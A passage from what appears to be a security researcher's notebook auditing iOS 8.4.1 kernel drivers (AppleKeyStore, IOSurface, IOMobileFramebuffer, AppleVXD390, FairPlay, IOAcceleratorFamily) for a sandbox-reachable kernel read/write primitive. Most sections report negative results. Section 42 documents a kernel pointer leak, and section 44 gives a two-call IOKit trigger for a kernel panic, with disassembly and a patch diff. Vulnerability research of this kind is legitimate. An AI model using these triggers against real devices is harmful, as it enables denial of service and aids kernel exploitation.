Re-examined the un-gated selector chain (`6, 9, 10, 11, 12, 18, 25, 30, 33,
40, 43` -> `0x80cd8ddc` -> `0x80ce4668` and the per-op/state bodies):

* `0x80cda6a8` always builds an `OSData` with the explicit
  `structureInputSize`; descriptor-backed input is mapped with a 0x1000 cap.
* `0x80cda644` (handle resolver) only compares/returns the handle; it does not
  index an array, so negative/special handles (-1/-2/-3) cannot become OOB
  indexes.
* The per-op bodies copy the passcode/ticket into a fixed 0x20-byte stack
  buffer and pass 0x20 as the destination size to `0x80cdf02c`; the copies at
  `0x80ce3160..0x80ce32a0`, `0x80ce3488`, `0x80ce35f2`, `0x80ce40e0`,
  `0x80ce4de4` are either constant-sized or allocate exactly the copied
  length.
* The keybag blob parser at `0x80ce3c5c` computes `end = bytes + len` and hands
  the blob to the DER helper wrapper at `0x80652274`
  (`bl 0x80652214` with an explicit end pointer), i.e. the parse is
  length-bounded at this layer.

No memory-safety bug surfaced in this pass.  The only remaining depth in the
KeyStore path is the shared CoreCrypto DER code (`0x80652214/0x806520a0`),
which is public Apple source and not a good novelty candidate.  The un-gated
KeyStore selectors look like another deliberately length-carrying interface,
consistent with the VXD390/H4CamIn pattern.

### 34.4 KeyStore, second pass: crypto, output and lifecycle
Continued the KeyStore audit after §34.3:

* **Keybag blob parser (`0x80cdea4c` / `0x80cdf7c0`).**  The DATA/SIGN block
  parser validates the block header against the input end
  (`if (block_len > input_len - 8 - off) error`), allocates a buffer of the
  block length, and copies exactly that many bytes.  The 0x28-byte ticket
  path also checks `len <= 0x27` before `memcpy` to a 0x28 stack buffer.
* **AES/XTS helper `0x80cdca20`.**  The length it receives is the 5th
  argument; it computes `(len >> 3) - 1` and rejects anything above 3, i.e.
  it caps the operation at 0x20 bytes before touching its stack buffers.
* **Output side.**  Selectors 6/9/10/11/12/30/33/40/43 write at most one
  u64 to `args->scalarOutput`, and each handler checks
  `scalarOutputCount` first; the structure-output path is not used by these
  handlers.  No write past the declared scalar count.
* **Lifetime.**  `start` (`0x80cda15c`) adds a 0x35-byte identity record to a
  global list keyed by the UC pointer (`0x80ce4de4`); `stop`
  (`0x80cda4c4`) closes the per-client keybag slots and removes the record
  (`0x80ce4e48`).  The record is copied by value (no pointers), and
  add/remove are balanced on both the success and failure paths.  No
  double-free or stale-pointer path was found.

Conclusion for the KeyStore surface: every attacker-controlled length in the
un-gated paths is either checked against the input end, capped at 0x20/0x28,
or used to size the allocation that receives the copy.  The remaining code is
public CoreCrypto DER.  I do not see a memory-corruption primitive here without
dynamic fuzzing, which would risk corrupting the device keybag; not recommended.

### 34.5 KeyStore dynamic probe (read-only / malformed inputs)
Backed up `/private/var/keybags/systembag.kb` (1495 bytes, md5
`1c281ad32a4c962b42126a2b677f3ba9`) to
`evidence/keybag_backup/systembag.kb`; after all tests the live file has the
same md5.  No panic, no keybag change.

On-device results (root, `IOServiceOpen(AppleKeyStore, type 0)`):

| call | result |
|---|---|
| sel 40, handle 0, type 0 | `kr=0` |
| sel 40, handle -1, type 0 | `0xE00002D0` (not privileged) |
| sel 30, handle 0, 0x28-byte arbitrary structure | `kr=0` |
| sel 30, handle -1, same | `0xE00002D0` |
| sel 6, 0/1 scalar counts, 40- and 264-byte blobs | `0xE00002BC` for **all** inputs (including len 0) |
| sel 6, empty input | `0xE00002BC` |
| sel 32 | `0xE00002E2` (NotPermitted) |
| sel 33 / 37 | `0xE00002C1` (NotPrivileged) |
| sel 25 | `0xE00002C2` (BadArgument) |

Notes:
* `IOConnectCallMethod`'s `scalarOutputCount` is in/out: passing 0 capacity
  makes every handler that expects one output scalar return BadArgument.  The
  earlier "everything is BadArgument" result was this probe bug, not the kext.
* Selector 6 is un-gated by count, but returns `kIOReturnNoMemory`
  (0xE00002BC) for every structure, valid or empty.  The parser path
  (`0x80ce1c60` → `0x80cdea4c`) allocates a buffer from a length; the uniform
  NoMemory suggests the length the core sees is not the user structure size
  (or the OSData is empty).  It is a functional dead end, not a memory-safety
  path we can steer.
* Selector 30 accepts an arbitrary blob with handle 0 and returns 0; its core
  only writes `[locker+0x64]` and guards it with `[locker+0x64] >= new`
  (shrink-only), so it cannot inflate a length.
* The un-gated selectors that do real work are either privilege-gated
  (33/37/40 with negative handles, 32) or reject the arguments (25).

Dynamic testing therefore did not expose a memory-corruption path.  The
remaining KeyStore target would be a longer structured fuzz of selector 30's
DER input with handle 0, but that parser is the public CoreCrypto DER code and
the handle-0 operation is shrink-only.  I am treating KeyStore as a negative
for the kernel-r/w goal.

### 34.6 Scaler `user_set_filter` length check — kernel enforces it
The Scaler method table (`0x8054f168`, 10 entries × 24 bytes) exposes
`user_set_filter` with a 0x20-byte structure input.  The handler at
`0x8054f4f4` only checks `len != 0`, and the callee `0x8054fb40` reads
fields at `+0..+0x18`, so a short structure looked like a missing-length OOB
read.  On-device, a 1-byte structure is rejected **before** the handler by the
generic `IOExternalMethod` size check; only a 0x20-byte input reaches it.
The handler then logs the expected fields:

```
setCustomFilter: inconsistent sizes given(expected):
  vTaps: 256(4), vPhases: 256(16), hTaps: 256(8), hPhases: 256(16)
```

So the kernel enforces the 0x20 size; there is no OOB read.  The address
field at `+0x18` is passed to `wireMemoryToKernel` (`0x8054f79c`), which calls
`IOMemoryDescriptor::withAddressRange(addr, len, options, [uc+0x94])`;
`[uc+0x94]` is the task argument from `withProvider` (`0x8054f8c8`), i.e. the
user task.  A correct call therefore only wires the caller's own user memory.
Scaler remains a negative for kernel r/w.

---

## 35. Mach-service surface: who can open what, and the daemons that matter, 2026-11-15

Parsed the full 8.4.1 profile set (`/tmp/ios-sb/iPad2,1_8.4.1_12H321`,
102 profiles) and the 351 `global-name` entries in `container.sb`'s
`mach-lookup` allow rule, then cross-referenced with `artifacts/mach_map.json`
(476 services).

### 35.1 No app-reachable daemon can open the two gated classes
The class census across all 102 profiles confirms §29: `IODARTMapperClient`
and `IOHIDEventServiceUserClient` appear in **no** profile.  So a compromised
*sandboxed* daemon still cannot reach `withBytes` or the DART leak.

Only two app-reachable daemons have iokit classes beyond the stock app list:

| daemon | extra classes |
|---|---|
| mediaserverd | AppleAVE, AppleH2/H3/H4/H6CamIn, AppleVXD375/390/393, AppleVXE380, H3H264, IOAccessoryManager, **IOAudio2Device, IOAudio2Transformer, IOAudioCodecs, IOStreamAudio**, IOUSBDeviceInterface, IOUSBInterfaceV2 |
| BTServer | AppleBaseband, **IOHIDResourceDeviceUserClient**, IOUserEthernetResourceUserClient |

The mediaserverd video/camera half was already audited (§30–§33).  The audio
half is the only untouched kernel-class group reachable through an
app-drivable daemon (CoreAudio → mediaserverd → IOAudio2Family).

### 35.2 IOAudio2Family on-device
Extracted the kexts from `kernelcache.raw`:
* `IOAudio2Family` at `0x80870000` (IOAudio2Device/Transformer/Stream).
* `IOAVFamily` at `0x80a0d000` (IOAVDevice/Controller/Service/Audio/Video/
  CEC; Lowtide-only, not app-reachable).
* `IODPFamily` at `0x80a3f000` (Lowtide-only).

The IOAudio2Transformer user client opens from root and selectors 0–4 return
`kr=0` with no arguments for `AppleAC3Passthrough`; `AppleSongbirdDriver`
returns NoMemory on 1/2.  `IOAudio2Device` (`AppleEmbeddedAudioDevice`,
`AppleUSBMike`) rejects `IOServiceOpen` with `0xE00002C7` for types 0–2, so
the device-side UC is not directly openable.  The transformer selectors look
like no-arg getters/setters; the app-side control is AC3 passthrough.  No
attacker length/pointer was found in the entry paths, but the per-selector
bodies were not fully reversed.

### 35.3 keybagd (app-reachable, but not a kernel-rw proxy)
`keybagd` publishes `com.apple.mobile.keybagd.mach` and
`com.apple.mobile.keybagd.xpc`, both lookup-able by stock apps.  It uses
`MOXPCTransportSetMessageHandler` (MobileSystemServices), not plain libxpc:
a raw `xpc_connection_create_mach_service` send gets `Connection interrupted`
immediately, so the wire format is the private transport.  The client API is
the private `MobileKeyBag.framework` (in the shared cache), which exports
`MKBKeyBagCopySytemSecretBlob`, `MKBKeyBagChangeSystemSecret*`,
`MKBKeyBagUnlock`, `MKBKeyBagKeyStash*`, `MKBKeyBagGetSystemGeneration`,
`MKBKeyBagCopyData`, etc.  The daemon has entitlement checks
(`CopyEntitlementValue`, "Command at index %d fails as it needs proper
entitlement") for the privileged commands.  This is a keybag-secret surface,
not a kernel-memory one; testing it would require reversing the transport or
calling the private framework as a sandboxed app.

### 35.4 VXD390 slot index is bounded
The mode-0/1/2 paths read `[client+0x84]` as the slot index into the
provider's 4-byte slot array (`provider+0xab4`).  The index is set by the
leaf setter at `0x80620eec` from the *slot allocator* loop (`r6 = 0..0xf`,
first free slot), not from the parameter block, so the cleanup write
`provider->array[index] = 0` is bounded to 0..15.  The earlier "unchecked
index" suspicion is dead.

Net: the mach-service census did not unlock either gated class.  The only
app-drivable daemon kernel surface left untested is mediaserverd's audio
path; the keybagd path is a separate (serious) userland/keybag surface.

### 35.5 IOAudio2 user-client selectors are no-arg
Swept `IOAudio2Transformer` (`AppleAC3Passthrough`, type 0) with 0/1/2
scalars, structure inputs of 0x10/0x20/0x100 bytes, and 0/1 scalar outputs:

* selectors 0–4 return `kr=0` **only** with zero scalars and zero structure;
  every other shape returns `kIOReturnBadArgument` (0xE00002C2);
* selector 5 is Unsupported;
* no selector returns an output scalar or accepts a buffer.

`IOAudio2Device` itself is not openable from userland:
`IOServiceOpen(AppleEmbeddedAudioDevice/AppleUSBMike, type 0..2)` returns
`0xE00002C7` (Unsupported), i.e. `newUserClient` cannot allocate the
`IOAudio2DeviceUserClient` class for those providers.  The audio data path is
driver-internal (DMA ring/engine), not a user-client parser.  The mediaserverd
audio surface is therefore a negative for a user-triggerable kernel bug, and
the mach-service census is exhausted for kernel-rw purposes.

---

## 36. VXD390 → FairPlay/KeyDelivery: a new app-influenced kernel path, 2026-11-15

The VXD390 mode paths call objects looked up by name, not internal codec
objects.  Resolved the VXD imports and the two lookup helpers:

```
0x8061e950: serviceMatching("com_apple_driver_FairPlayIOKit")
            + waitForService + safeMetaCast -> [uc+0x6c]
0x8061e9ac: serviceMatching("com_apple_driver_KeyDeliveryIOKit")
            + waitForService + safeMetaCast -> [uc+0xc0]
```

So the mode-0/1/2 virtual calls at `[obj]->vtable[0x348/0x350/0x354]`
are **FairPlayIOKit / KeyDeliveryIOKit service methods**, called with the
VXD parameter-block pointer and slot values.  This is a mediaserverd-only
path: app → VideoToolbox → VXD390 → FairPlay/KeyDelivery.

FairPlay kext extracted from `kernelcache.raw` file `0x530000`,
`__TEXT` `0x80578000` (size 0x6f000), identifier
`com.apple.driver.FairPlayIOKit`; service class name
`com_apple_driver_FairPlayIOKit`, UC class
`com_apple_driver_FairPlayIOKitUserClient`.

Service vtable (function base `0x805e70e8`):

| slot | target |
|---|---|
| +0x340 | 0x80578dd4 |
| +0x344 | 0x80578e04 |
| **+0x348** | **0x80578e0c** (wrapper → 0x805c1614) |
| +0x34c | 0x80578e2c (wrapper → 0x805c3ea4) |
| **+0x350** | **0x80578e4c** (wrapper → 0x80587734) |
| **+0x354** | **0x80578e70** (wrapper → 0x80587500) |
| +0x358 | 0x80578da0 (wrapper → 0x8057e6dc) |
| +0x35c | 0x80578e80 |
| +0x360 | 0x80578e84 |
| +0x364 | 0x80578de4 (wrapper → 0x805c3f48) |
| +0x368 | 0x80578e88 (larger decrypt/session path) |
| +0x36c | 0x80578f6c (larger decrypt/session path) |

The wrappers forward the VXD-supplied register/stack arguments into the
FairPlay crypto core.  Next step is to trace what `0x805c1614`,
`0x80587734`, `0x80587500` do with the VXD block pointer and the slot value,
and whether the slot value is a FairPlay session handle that can be forged
from the VXD parameter block.  This is a new, non-public, stock-app-influenced
kernel surface and the strongest remaining novel lead.

### 36.1 What VXD passes into FairPlay
From `0x8061fb1c` (mode 0):

```
r1 = [driver + 0x70 + slot*4]   ; FairPlay session handle/slot value
r2 = bitstream pointer          ; [uc+0x198] + offset, app-influenced
r3 = count                      ; [param+0x868], checked <= 0x100
stack[0] = original r3
```

The slot value is written by the driver's session helper
`0x8061fb08` (`array[slot] = *value; bytearray[slot] = 0`) from an internal
FairPlay call, not from the parameter block.  Mode 1 uses the same shape with
`[driver+0xc4+slot*4]` and a fixed count 2/4; mode 2 forwards the block
pointers and selector 6 to the KeyDelivery object.

The FairPlay service wrappers at `+0x348/+0x350/+0x354` receive the session
slot value, the bitstream pointer and the count, then call the obfuscated
core (`0x805c1614`, `0x80587734`, `0x80587500`).  The open question is whether
the core trusts the count/pointer or re-derives a length from the bitstream.
That is the next concrete RE step; the crypto core is intentionally opaque
(stack canaries, obfuscated constants, indirect dispatch), so this is a
multi-hour audit rather than a quick win.

### 36.2 FairPlay wrapper internals (first pass)
The three VXD targets are thin trampolines:

```
0x805c1614 / 0x80587734 / 0x80587500
  save r0..r3 (+ stack args) into a block on the stack
  compute an obfuscated index from the stack address
  selected = table[index] - 0xe
  call selected(&block)
```

The table base is reached through `0x805e70ac -> 0x805e7c20`, i.e. the
entries live at `0x805e797c + index*4` and point into the FairPlay text
(e.g. `0x805d4e00`, `0x805cd624`, `0x805c6750`).  The index is derived from
the stack address and obfuscated constants, so the selected crypto primitive
is not statically obvious from the VXD arguments.  The wrappers themselves do
not validate a length; the selected primitive receives the argument block
(session handle, bitstream pointer, count).

### 36.3 IOMFB table correction
The earlier assumption that `[provider+0x6bc]` is the UC's `sMethods` table is
wrong: `0x80a96c7e..0x80a96c8a` initializes `[driver+0x6bc]` as a
head/tail list (`[+0x6bc]=0`, `[+0x6c0]=&[+0x6bc]`, `[+0x6c4]=0`), not a
59-entry dispatch array.  The IOMFB selector table source is still
unresolved; the UC's `[this+0x9c]` table comes from somewhere else.

### 36.4 FairPlay obfuscated index resolves to a single primitive
Emulated the hash at `0x805c4504` used by the `+0x354` wrapper
(`0x80587500`).  It only consumes the low byte of `(sp+4) ^ 0x6a62bff6`;
for all 256 possible low bytes it returns **index 234**.

```
table[234] = 0x805877ef   (biased; actual target = 0x805877ef - 0xe = 0x805877e0)
```

So the `+0x354` method always lands on `0x805877e0`, a large function with a
`0xe00`-byte stack frame.  Its entry stores the argument block pointer at
`[sp+0x55c]` and then runs the obfuscated constant setup.  The next question is
whether it copies a VXD-supplied count (<=0x100) as bytes/blocks into that
0xe00 frame; `0x100` blocks of 16 bytes would be 0x1000, over the frame.  That
is the concrete overflow hypothesis to check in `0x805877e0`.

IOMFB table update: no static 59-entry `IOExternalMethodDispatch` array was
found in `iomfb.bin` or the kernel `__DATA`; the table is built/copied at
runtime somewhere else, so the swap/rect handler audit needs a different
anchor.

---

## 37. IOSurface `set_surface_handle` locking — no new race, 2026-11-15

Mapped the 12-entry IOSurface UC dispatch table (`0x8053cf80`) and audited
the non-create mutators:

| sel | handler | note |
|---|---|---|
| 1 | 0x80538a98 | 1 scalar |
| 7 | 0x80538e08 | `set_surface_handle(index, handle)` |
| 10 | 0x80539058 | 1 scalar in/out |
| 11 | 0x80538378 | variable struct |

`0x80538e08` takes the UC lock at `[uc+0x78]` (`0x8053a520`), bounds-checks
`index < [uc+0xa4]`, loads `[uc+0xa0][index]`, calls `0x80535c80`, and
unlocks (`0x8053a530`).  The lookup/create paths use the same lock.  No
missing-lock or double-unlock was found in this mutator.

The only IOSurface lifetime bug we can point at remains the public
CVE-2017-6979 createSurface race (`driver->create` at `0x80538a2e`, lock at
`0x80538a3a`), which is deliberately not being used.  A *different* race
would need a deeper concurrent trace of `createSurface` / `set_surface_handle`
/ `removeSurface`; not demonstrated here.

---

## 38. IOSurface create: extreme geometry and plane properties — all rejected, 2026-11-15

`IOSurfaceRootUserClient` sel0 was driven with extreme property dicts:
width/height/bytesPerRow/allocSize at `0xffffffff`, `0x40000000`, 65536²,
`AllocSize` 1 and `0xffffffff`, and one/two-plane `IOSurfacePlaneInfo`
arrays with base/size/offset/width/height at `0xffffffff` and near
`0xfffff000`.

Every case returned `kIOReturnBadArgument` (0xE00002C2); the create parser's
32-bit size checks and plane-overlap checks held.  No kernel panic; the device
stayed up.  (The probe itself aborted on the last case because its 1024-byte
XML buffer overflowed in userland — a harness bug, not the parser.)

So the IOSurface create parser is not a soft target for extreme geometry.
Together with §37, the only IOSurface lifetime bug remains the public
CVE-2017-6979 createSurface race.

---

## 39. FairPlay/KeyDelivery VXD path is a dead end, 2026-11-15

Both services exist on-device:

```
com_apple_driver_FairPlayIOKit      class com_apple_driver_FairPlayIOKit
com_apple_driver_KeyDeliveryIOKit   class com_apple_driver_KeyDeliveryIOKit
```

The KeyDelivery implementation is not the FairPlay kext; it is the kext at
`kernelcache.raw` file `0x5a7000`, `__TEXT 0x805ef000` (size 0x2b000).
Its service vtable is at `0x8061a188`; the VXD mode-1 call target is:

```
+0x350 = 0x805efde0
  0x805efde0  ldr r0, [pc]   ; 0xffff58db
  0x805efde2  bx lr
```

i.e. **a stub that returns 0xffff58db** and touches nothing.  The other
KeyDelivery methods at +0x34c/+0x354 are also small thunks into the DRM core,
but the mode-1 path specifically calls the stub.

FairPlay `+0x348` is the `0x80578e0c` wrapper analyzed in §36; it discards the
VXD bitstream pointer/count (the obfuscated block it passes contains only the
service pointer, a computed value, `&sp` and a canary), and the selected
primitive is a fixed obfuscated routine.  So the VXD mode-0/1/2 calls do not
hand app-controlled data to a FairPlay/KeyDelivery parser in a traceable way;
mode 1 is literally a constant error.

Conclusion: the VXD390 → FairPlay/KeyDelivery lead is closed as a dead end.
It is not a viable novel kernel-rw path.

---

## 40. IOMFB selector table recovered (it is runtime-built) — no unchecked selector, 2026-11-15

The 59-entry `IOExternalMethodDispatch` table used by
`IOMobileFramebufferUserClient` is **not static**: it is a zero-filled
global in the kext's `__DATA` at VA **0x80aa5f28**, which
`IOMobileFramebufferUserClient::start()` (0x80a9c77c) fills in at runtime
and stores at `[uc+0x9c]`.

The getter `0x80a9d360`:
```
cmp   r2,#0x39
ldrls.w r0,[r0,#0x9c]
addls.w r0,r0,r2,lsl#2    ; r2*20
```
so the UC indexes `table[selector]` exactly as expected, with entry layout
`{fn, scalarInputCount, structureInputSize, scalarOutputCount,
structureOutputSize}` (confirmed against `IOUserClient::externalMethod`
at 0x80328c20, which compares `dispatch[1]` to `args+0x18` and
`dispatch[2]` to `args+0x20`).

`artifacts/iomfb_table.py` emulates the initializer and prints all 59
entries (`artifacts/iomfb_table.txt`).  The full table is in the artifact;
the only entries with a non-zero structure size are:

| sel | scalarIn | structIn | scalarOut | structOut |
|---|---|---|---|---|
| 5 | 0 | **0xffffffff** | 0 | 0 |
| 17 | 0 | 0xc0c | 0 | 0 |
| 24 | 0 | 0 | 0 | 0x10 |
| 27 | 0 | 0 | 0 | 0xc0c |
| 29 | 0 | 0 | 0 | 8 |
| 42 | 0 | 0 | 0 | 0x14 |
| 43 | 0 | 4 | 0 | 0 |
| 44 | 0 | 0x10 | 0 | 0 |
| 54 | 0 | 0 | 0 | 0x48 |
| 55 | 0 | 0x48 | 0 | 0 |
| 56 | 0 | 0x6c | 0 | 0 |

None of these is a hole:

* sel5 (`structIn = 0xffffffff`, i.e. "accept any size") is the swap
  submit path; its handler `0x80a9d404` checks `structureInputSize == 0x14c`
  before touching the buffer, and the framework has already copied the
  user-supplied size into a kernel buffer of that size.
* sel17, 27, 42, 43, 44, 54, 55, 56 all dispatch through driver-vtable
  slots that are **stubs returning `kIOReturnUnsupported` (0xE00002C7)**:
  0x80a99864, 0x80a9985c, 0x80a99874, 0x80a9986c, 0x80a9988c, etc.
* sel24 (`structOut = 0x10`) is a getter that forwards to an internal
  object (`[provider+0x5e0]->vtable[0x70]`) with a constant attribute id.
* sel29 (`structOut = 8`) is `0x80a9a620`; it writes exactly two floats
  (`vstr s0,[r4]`, `vstr s1,[r4,#4]`), matching the declared 8 bytes.
* sel56 is `0x80a9c304`, which just does `movs r0,#0; bx lr`.

So the "runtime-built table" question is answered, but it yields no
size-mismatch primitive: every declared size either matches the handler or
the handler is a stub.  IOMFB is closed as a novel r/w surface.

---

## 41. DRM/KeyDelivery services are root-only — not reachable by a stock app, 2026-11-15

Runtime check with the stock container profile applied via `sandbox_init`
and uid 501 (probe `poc/drm_reach.c`):

```
--root
AppleVXD390                       type 1 open=0
com_apple_driver_KeyDeliveryIOKit type 0..3 open=0
com_apple_driver_FairPlayIOKit    type 0..3 open=0
--sb (uid 501, container_8.4.1.sb)
AppleVXD390                       type 0..3 open=0xE00002E2
com_apple_driver_KeyDeliveryIOKit type 0..3 open=0xE00002E2
com_apple_driver_FairPlayIOKit    type 0..3 open=0xE00002E2
```

This is consistent with the profile: the only DRM class in
`container_8.4.1.sb` is `com_apple_driver_FairPlayIOKitUserClient`, and even
that one requires an entitlement (`com.apple.private.signing-identifier` =
iBooks/iTunesU, or `com.apple.container2`).  `AppleVXD390` and
`KeyDeliveryIOKit` are not listed at all.

So the entire main-kernel DRM/KeyDelivery core is **unreachable from a
stock third-party app**.  Any bug found there would only be usable from a
root/entitled context, or indirectly through a daemon such as
mediaserverd (which is the remaining, separate, userland-influence chain).

The next useful question is therefore not the KeyDelivery core but
AppleVXD390's own parser, because mediaserverd can submit video data to
VXD.  That is tracked as the daemon-influence part of the work.

---

## 42. AppleVXD390 user client: full selector map, a kernel-pointer leak, 2026-11-15

The VXD UC has a **static** 10-entry dispatch table at `0x8063d8f0`
(dispatcher 0x80620d40: `cmp r1,#9; bhi`; `r3 = r1*5`; `&table[sel*20]`):

| sel | handler | structIn | structOut | notes |
|---|---|---|---|---|
| 0 | 0x80620f18 | 0xc0 | 0x28 | open decoder (mode at in+8) |
| 1 | 0x80621164 | 4 | 0x108 | flush/collect; copies count-indexed arrays |
| 2 | 0x80621284 | 0x86c | 0x41c | MPEG4 decode / parser |
| 3 | 0x80620cac | 8 | 4 | control passthrough (word0 <= 0x80) |
| 4 | 0x80620cd0 | 4 | 4 | control passthrough |
| 5 | **0x80620cf4** | 0x61c | 4 | `bx lr` |
| 6 | 0x80620cf8 | 4 | 4 | provider power/init calls |
| 7 | 0x80620d14 | 0x10 | 4 | @0x806215b8 |
| 8 | 0x80620d1c | 4 | 4 | returns `[uc+0x1f0]` |
| 9 | 0x80620d38 | 4 | 4 | @0x806216bc |

**Selector 5 is a bare `bx lr`.**  The dispatch action is called as
`(target, reference, args)`, so it returns `r0` = the user-client object's
kernel address as the `IOReturn`.  On-device:

```
sel=5 kr=0x97f9b600 osz=4
```

i.e. a **kernel heap pointer disclosure** through
`IOConnectCallMethod`'s return value.  (Selector 8 would disclose
`[uc+0x1f0]`, the decoder buffer pointer, once a decoder is open; it is 0
before that.)

That is a real but low-impact bug: it leaks an address, not a read/write
primitive, and — see §41 — the VXD UC is not openable from the stock app
sandbox.  It is useful only as an info leak for a different bug.

Selector 2 (the MPEG4 path) was audited for unchecked lengths.  Its entry
code bounds every user-supplied offset/length pair against the UC's
bitstream window (`[uc+0x1b8]` for the first pair, `[uc+0x218]` for the
second), rejects negative/`>=0x20000000` values, checks `off+len`, and
clamps `[in+0x868] <= 0x100` before the parser call.  The two late
count-indexed copies to `structOut` (out+8 and out+0x88, 32 words each) use
counts `[uc+0x90]`/`[uc+0x114]` which are zeroed at handler entry and only
written by the decoder's own state machine; no user path to set them was
found in the static audit.

The decoder open itself (sel0) requires a valid firmware/config handshake:
with a zeroed 0xc0 request and mode 1 or 2 it fails early with
`0xE00002BD`, so the MPEG4 parser could not be reached with trivial
requests.  Reaching it needs a working firmware-open sequence, which is a
separate (large) RE task.

---

## 43. Daemon-influence census: only mediaserverd and BTServer matter, 2026-11-15

Extracted the `global-name` allowlist from the stock `container.sb` (308
literal names), mapped each service to its daemon with
`artifacts/mach_map.json`, and intersected each daemon's own sandbox profile
with the write-capable kernel user clients.  122 daemons are app-reachable;
only these have interesting UCs:

| daemon | services | notable kernel UCs |
|---|---|---|
| **mediaserverd** | 31 | AppleVXD375/390/393, FairPlayIOKit, AppleAVE, H2/H3/H4/H6CamIn, AppleJPEG, IOMobileFramebuffer, IOSurface*, IOAccel*, IOAudio2*, AppleKeyStore, IOHIDResource |
| BTServer | 3 | AppleBasebandUserClient, IOHIDResourceDeviceUserClient, AppleKeyStore |
| geod, passd | 1-2 | IOMobileFramebuffer, AppleKeyStore |
| 11 others | 1 each | AppleKeyStore only |

So the app→daemon→kernel surface with *write* potential is exactly
**mediaserverd** (video/audio/camera/display) and **BTServer**
(baseband/HID); the KeyStore-only daemons add nothing we did not already
audit.  This matches the earlier census and rules out a new daemon chain.

The only concrete chain is:

```
app (no entitlement)
  -> com.apple.mediaserverd            (allowed by container.sb)
  -> AppleVXD390UserClient             (allowed by mediaserverd.sb)
  -> VXD MPEG4 decode (sel0/sel2)
```

That is the same VXD surface as §42.  It is a *video-parser* surface:
reaching it requires producing a valid decoder-open handshake and MPEG4
data, and any bug found there would be in VXD's kernel parser, not in a
userland daemon.  No daemon memory-safety bug was found or demonstrated in
this pass; the census only shows where such a bug would have to live.

Net result for the three long shots:

1. **Main-kernel DRM/KeyDelivery core** — root-only; the stock app cannot
   even open the user clients (§41).  Dead for this threat model.
2. **IOMFB runtime table** — fully recovered; every entry is either exact
   size-checked, a getter, or a `kIOReturnUnsupported` stub (§40).
   No primitive.
3. **Userland daemon** — no new daemon with a write-capable UC; the only
   bridge is mediaserverd→VXD, i.e. item 2.1 above.  No daemon bug found.

No novel, stock-reachable kernel read/write primitive was found.  The two
non-public bugs documented earlier (`IOHIDEvent::withBytes`,
IODARTMapper mapping leak) remain sandbox-gated and are not write
primitives.  The only demonstrated r/w primitive on this device is still
the public CVE-2017-6979 IOSurface race, which is deliberately not used.

---

## 44. NEW: stock-reachable kernel panic in IOAcceleratorFamily
##     (`clientMemoryForType`, missing null check), 2026-11-15

### Trigger

Two calls from a **stock-sandboxed third-party app** (uid 501, the actual
`container.sb` applied with `sandbox_init`):

```c
IOServiceOpen(SGXDriver543RC2, mach_task_self(), 0, &conn);   // succeeds
IOConnectMapMemory(conn, 0, mach_task_self(), &addr, &size, 0); // panic
```

`type 0` maps to the `IOAccelContext`-family user client.  Opening the type
and exiting is fine; the panic happens *inside* the `memoryType 0` map call.
The sibling `AppleJPEGDriver`/`IOSurface` classes are irrelevant here; the
crash is in `IOAcceleratorFamily`.

Probe: `poc/gpu_one.c` (`gpu_one t:0 m:0 sb m`).  Reproduced on three
separate boots; the unslid faulting PC is identical every time.

### Panic

```
panic(cpu 0 caller 0x8eeb8e95): kernel abort type 4:
      fault_type=0x1, fault_addr=0x0
pc: 0x8f8ad390  lr: 0x8f8ad13b   (slide 0xee00000)
unslid pc = 0x80aad390  (IOAcceleratorFamily __TEXT)
r0: 0x00000000   ...
Panicked task ... pid 592: gpumm2
```

Saved: `artifacts/evidence/panics/panic_latest.ips`,
`artifacts/evidence/panics/p2.ips`.

### Cause

`IOAccelContext::clientMemoryForType` starts at **0x80aacf68**.  For
`memoryType == 0` it takes the branch at 0x80aad112, then either allocates
a descriptor (storing it at `[this+0x138]`) or jumps to the shared return
epilogue at **0x80aad38c**:

```
; 8.4.1
0x80aad38c  ldr.w r0, [r4, #0x138]   ; descriptor
0x80aad390  ldr   r1, [r0]           ; <-- r0 == 0 -> fault at 0
0x80aad392  ldr   r1, [r1, #0x10]    ; retain()
0x80aad394  blx   r1
0x80aad396  str   r5, [sl]           ; *options = 0
0x80aad39a  ldr   r0, [r4, #0x138]
0x80aad39e  str   r0, [fp]           ; *descriptor = null
```

The early-out conditions (`[this+0x13c] >= [this+0x140]`, or the capacity
check at 0x80aad144 failing) jump straight to 0x80aad38c **without a null
check**.  On a fresh user client both fields are 0, so the very first
`memoryType 0` map takes the early-out and dereferences the still-NULL
`[this+0x138]`.

### Confirmed fix in 10.3.3 (patch diff)

The 10.3.3 build (`IOAcceleratorFamily 311.11`, extracted at
`/tmp/cmp/1033/accel.bin`, base 0x80d10000) has the same function and the
same epilogue at **0x80d13dec**, but adds the check:

```
0x80d13dc0  ldr.w r8, [r4, #0x138]
0x80d13dc4  cmp.w r8, #0
0x80d13dc8  beq   0x80d13e3e     ; <-- missing in 8.4.1
0x80d13dca  ldr.w r0, [r8]
...
0x80d13dec  ldr.w r0, [r4, #0x138]
0x80d13df0  ldr   r1, [r0]
0x80d13df2  ldr   r1, [r1, #0x10]
0x80d13df4  blx   r1
```

So this is a genuine 8.4.1 bug that Apple fixed later by adding a null
check.

### Impact

Any App Store app can panic/reboot the device with two IOKit calls.  The
null is a field that only the driver writes, and the epilogue calls
`retain()` (slot 0x10) — not `release()` — on it, so I found no way to
turn it into a use-after-free or a controlled call.  It is a **DoS**, not
a kernel read/write primitive.  Still, it is a new, non-public-as-far-as-
we-know stock-reachable kernel bug (not the public IOSurface race), and
it validates the 8.4.1→10.3.3 patch-diff approach.

Reproducer: `poc/gpu_one.c`.  Device artifacts removed; keybag unchanged.

---

## 45. Patch-diff B: 8.4.1 vs 10.3.3 — one confirmed fix, one open lead, 2026-11-15

### Toolchain

* Downloaded iPhone5,1 **10.3.3 (14G60)** IPSW.
* The 10.3.3 kernelcache is an **img3** (`3gmI`), DATA tag = `complzss`.
  `artifacts/lzss.py` decodes it (Apple's variant uses an **absolute 4 KB
  ring index**, not a distance; ring starts at 4078, space-filled).  Result:
  `/tmp/ipsw1033/kc1033.raw` (20,566,016 bytes, Mach-O).
* `artifacts/kext_extract.py` extracts prelinked kexts by `__TEXT` VA
  (10.3.3 prelink delta 0x80057000).  Extracted into `/tmp/cmp/1033/`:
  IOSurface 159.9, AppleVXD390 5.51.0, AppleJPEGDriver 4.3.51,
  AppleKeyStore, IOAcceleratorFamily 311.11, IMGSGX543RC2 129.

### Confirmed fix

The GPU `clientMemoryForType` null deref (§44) is confirmed as a real
fixed bug: 10.3.3 adds `cmp r8,#0; beq` at 0x80d13dc4, exactly where
8.4.1 dereferences `[this+0x138]` unchecked.  This is the one *confirmed*
8.4.1→10.3.3 security fix found so far, and it is reachable from the
